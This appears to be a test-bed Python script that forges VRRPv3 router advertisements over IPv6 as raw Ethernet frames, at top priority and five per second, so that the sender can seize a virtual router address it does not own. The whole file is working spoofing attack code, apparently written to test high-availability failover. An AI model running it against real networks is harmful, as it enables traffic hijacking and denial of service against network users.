# SPDX-License-Identifier: GPL-2.0-only
"""Send forged VRRPv3 adverts over IPv6 as raw Ethernet frames (Q-HA-51), so the forger needs none of the addresses it claims:
forge.py <iface> <src-ll> <dst-ll> <dst-mac> <vrid> <vip-ll> <seconds>. Priority 255, hop limit 255, one per 0.2 s. Run in the bed's client namespace."""
import socket
import struct
import sys
import time

iface, src, dst, dmac, vrid, vip, secs = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4], int(sys.argv[5]), sys.argv[6], float(sys.argv[7])
s6, d6 = socket.inet_pton(socket.AF_INET6, src), socket.inet_pton(socket.AF_INET6, dst)


def csum(b):
    if len(b) % 2:
        b += b"\0"
    t = sum(struct.unpack("!%dH" % (len(b) // 2), b))
    while t >> 16:
        t = (t & 0xFFFF) + (t >> 16)
    return ~t & 0xFFFF


vrrp = bytearray(bytes([0x31, vrid, 255, 1]) + (100).to_bytes(2, "big") + b"\0\0" + socket.inet_pton(socket.AF_INET6, vip))
pseudo = s6 + d6 + struct.pack("!I3xB", len(vrrp), 112)
vrrp[6:8] = struct.pack("!H", csum(pseudo + bytes(vrrp)))
ip6 = struct.pack("!IHBB", 6 << 28, len(vrrp), 112, 255) + s6 + d6
p = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
p.bind((iface, 0))
smac = bytes.fromhex(open("/sys/class/net/%s/address" % iface).read().strip().replace(":", ""))
frame = bytes.fromhex(dmac.replace(":", "")) + smac + b"\x86\xdd" + ip6 + bytes(vrrp)
end = time.time() + secs
while time.time() < end:
    p.send(frame)
    time.sleep(0.2)
